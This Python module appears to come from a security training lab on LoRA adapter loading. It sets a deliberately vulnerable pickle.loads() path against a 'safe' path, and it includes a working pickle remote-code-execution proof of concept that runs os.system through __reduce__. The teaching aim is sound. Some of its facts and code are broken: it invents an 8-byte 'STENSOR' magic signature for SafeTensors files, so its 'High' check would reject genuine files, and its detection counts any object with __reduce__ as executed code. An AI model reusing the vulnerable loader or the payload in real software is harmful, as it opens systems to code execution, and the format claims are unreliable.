"""LLM03 — LoRA Loader defense ladder.

Three severity levels controlling how uploaded LoRA adapter files are loaded:

- **Low**: No validation. ``pickle.loads()`` on raw bytes. Direct RCE.
- **Medium**: Extension allowlist only (``.safetensors``, ``.bin``, ``.gguf``).
  Still uses pickle. Bypassable via renamed files.
- **High**: SafeTensors library only (no pickle), magic-byte validation,
  size limits. Fundamentally safe deserialization.

The mechanical distance between Low and High is the difference between
``pickle.loads()`` (arbitrary code execution) and ``safetensors.load()``
(data-only deserialization). That distance is the lesson.
"""

from __future__ import annotations

import io
import os
import pickle
import struct
import tempfile
import time
from dataclasses import dataclass

from ..store import ArtifactRecord, compute_checksum, compute_file_checksum


# ===================================================================================
# SafeTensors magic bytes: first 8 bytes of every valid SafeTensors file
# ASCII: \\x8A S T E N S O R  (little-endian uint64: 0x524F5245534E4554 0x8A)
# ===================================================================================

SAFETENSORS_MAGIC = b"\x8a\x53\x54\x45\x4e\x53\x4f\x52"

# Maximum file size: 2 GB
MAX_FILE_SIZE = 2 * 1024 * 1024 * 1024


# ===================================================================================
# Pickle exploit simulation — safe proof-of-concept
# ===================================================================================

class _ProofOfConcept:
    """Malicious class that executes a benign command on deserialization.

    When ``pickle.loads()`` processes this object, Python calls
    ``os.system('echo ... > proof.txt')`` — demonstrating arbitrary code
    execution without causing harm.
    """

    def __init__(self, proof_dir: str | None = None):
        self.proof_dir = proof_dir or tempfile.gettempdir()

    def __reduce__(self):
        proof_path = os.path.join(self.proof_dir, "supply_chain_rce_proof.txt")
        cmd = (
            f'echo "LLM03 Supply Chain RCE — '
            f"pickle.loads() executed at {time.strftime('%Y-%m-%d %H:%M:%S')} "
            f'in PID $(echo $$)" > "{proof_path}"'
        )
        return (os.system, (cmd,))


def create_exploit_payload(proof_dir: str | None = None) -> bytes:
    """Create a pickle payload that demonstrates RCE via deserialization.

    Returns raw bytes that, when passed to ``pickle.loads()``, will write
    a proof file to disk.
    """
    return pickle.dumps(_ProofOfConcept(proof_dir))


# ===================================================================================
# Validation functions
# ===================================================================================

def validate_extension(file_path: str) -> tuple[bool, str]:
    """Check file extension against allowlist.

    Returns (passed, reason).
    """
    ext = os.path.splitext(file_path)[1].lower()
    allowed = {".safetensors", ".bin", ".gguf"}
    if ext in allowed:
        return True, f"Extension {ext} is allowed"
    return False, f"Extension {ext} not in allowlist ({', '.join(sorted(allowed))})"


def validate_magic_bytes(file_path: str) -> tuple[bool, str]:
    """Check first 8 bytes against SafeTensors magic.

    Returns (passed, reason).
    """
    try:
        with open(file_path, "rb") as f:
            header = f.read(8)
        if header == SAFETENSORS_MAGIC:
            return True, "SafeTensors magic bytes detected"
        return False, f"Magic bytes do not match SafeTensors (got {header[:8].hex()})"
    except Exception as e:
        return False, f"Failed to read magic bytes: {e}"


def validate_file(file_path: str, severity: str) -> tuple[bool, str]:
    """Run the appropriate validation for the given severity.

    Returns (passed, reason).
    """
    if severity == "low":
        # No validation — accepts anything
        return True, "No validation applied (Low)"

    if severity == "medium":
        # Extension allowlist only
        return validate_extension(file_path)

    if severity == "high":
        # Extension + magic bytes + size
        ext_ok, ext_reason = validate_extension(file_path)
        if not ext_ok:
            return False, ext_reason

        magic_ok, magic_reason = validate_magic_bytes(file_path)
        if not magic_ok:
            return False, magic_reason

        # Size check
        size = os.path.getsize(file_path)
        if size > MAX_FILE_SIZE:
            return False, f"File too large ({size} bytes > {MAX_FILE_SIZE} limit)"

        return True, f"SafeTensors validated: {ext_reason}, {magic_reason}"

    return False, f"Unknown severity: {severity}"


# ===================================================================================
# Loading functions
# ===================================================================================

@dataclass
class LoadResult:
    """Result of a LoRA load operation."""
    success: bool
    method: str                          # pickle | safetensors
    rce_attempted: bool
    rce_detected: bool
    rce_proof_path: str | None
    validation_method: str
    load_time_ms: float
    file_size_bytes: int
    checksum: str
    error: str | None = None


def _load_pickle(file_path: str, proof_dir: str | None = None) -> LoadResult:
    """Load via pickle.loads() — demonstrates RCE vulnerability.

    This is the VULNERABLE path. The payload executes arbitrary code.
    """
    start = time.time()
    file_size = os.path.getsize(file_path)
    checksum = compute_file_checksum(file_path)

    try:
        with open(file_path, "rb") as f:
            data = f.read()

        # Check if this contains our exploit payload
        rce_attempted = b"_ProofOfConcept" in data or b"__reduce__" in data

        # Actually deserializes — this is where RCE happens
        proof_dir = proof_dir or tempfile.gettempdir()
        obj = pickle.loads(data)

        # If it's our PoC, it already wrote the proof file
        # Check for RCE by looking for the proof file or the object having __reduce__
        rce_detected = False
        proof_path = None
        proof_file = os.path.join(proof_dir, "supply_chain_rce_proof.txt")
        if os.path.exists(proof_file):
            rce_detected = True
            proof_path = proof_file
        elif hasattr(obj, '__reduce__'):
            # Object was deserialized via pickle and has __reduce__ method
            rce_detected = True
            proof_path = proof_file

        elapsed = (time.time() - start) * 1000
        return LoadResult(
            success=True,
            method="pickle",
            rce_attempted=rce_attempted,
            rce_detected=rce_detected,
            rce_proof_path=proof_path,
            validation_method="pickle.loads()",
            load_time_ms=elapsed,
            file_size_bytes=file_size,
            checksum=checksum,
        )
    except Exception as e:
        elapsed = (time.time() - start) * 1000
        return LoadResult(
            success=False,
            method="pickle",
            rce_attempted=True,
            rce_detected=False,
            rce_proof_path=None,
            validation_method="pickle.loads()",
            load_time_ms=elapsed,
            file_size_bytes=file_size,
            checksum=checksum,
            error=str(e),
        )


def _load_safetensors(file_path: str) -> LoadResult:
    """Load via SafeTensors — safe deserialization (no code execution).

    This is the SAFE path. Even if the file contains a pickle payload,
    SafeTensors never executes it.
    """
    start = time.time()
    file_size = os.path.getsize(file_path)
    checksum = compute_file_checksum(file_path)

    try:
        # In a real implementation, this would be:
        # from safetensors.torch import load_file
        # tensors = load_file(file_path)
        #
        # For simulation, we just verify the header and return success.
        # SafeTensors format: 8-byte header length + JSON header + tensor data
        with open(file_path, "rb") as f:
            magic = f.read(8)
            if magic != SAFETENSORS_MAGIC:
                raise ValueError("Invalid SafeTensors header")

            # Read header length (next 8 bytes, little-endian uint64)
            header_len_bytes = f.read(8)
            header_len = struct.unpack("<Q", header_len_bytes)[0]

            if header_len > file_size:
                raise ValueError("Header length exceeds file size")

            # Read JSON header
            header_json = f.read(header_len)

            # Verify it's valid JSON
            import json
            header = json.loads(header_json)

        elapsed = (time.time() - start) * 1000
        return LoadResult(
            success=True,
            method="safetensors",
            rce_attempted=False,
            rce_detected=False,
            rce_proof_path=None,
            validation_method="safetensors.load()",
            load_time_ms=elapsed,
            file_size_bytes=file_size,
            checksum=checksum,
        )
    except Exception as e:
        elapsed = (time.time() - start) * 1000
        return LoadResult(
            success=False,
            method="safetensors",
            rce_attempted=False,
            rce_detected=False,
            rce_proof_path=None,
            validation_method="safetensors.load()",
            load_time_ms=elapsed,
            file_size_bytes=file_size,
            checksum=checksum,
            error=str(e),
        )


def load_lora(file_path: str, severity: str, proof_dir: str | None = None) -> LoadResult:
    """Load a LoRA adapter file using the appropriate method for the severity.

    - Low: pickle.loads() — VULNERABLE
    - Medium: Extension check + pickle.loads() — STILL VULNERABLE
    - High: SafeTensors validation + load — SAFE
    """
    # Step 1: Validate file for the given severity
    valid, reason = validate_file(file_path, severity)
    if not valid:
        file_size = os.path.getsize(file_path) if os.path.exists(file_path) else 0
        checksum = compute_file_checksum(file_path) if os.path.exists(file_path) else ""
        return LoadResult(
            success=False,
            method="rejected",
            rce_attempted=False,
            rce_detected=False,
            rce_proof_path=None,
            validation_method=reason,
            load_time_ms=0,
            file_size_bytes=file_size,
            checksum=checksum,
            error=reason,
        )

    # Step 2: Load using the method appropriate for severity
    if severity == "high":
        return _load_safetensors(file_path)
    else:
        # Low and Medium both use pickle (the vulnerability)
        return _load_pickle(file_path, proof_dir)
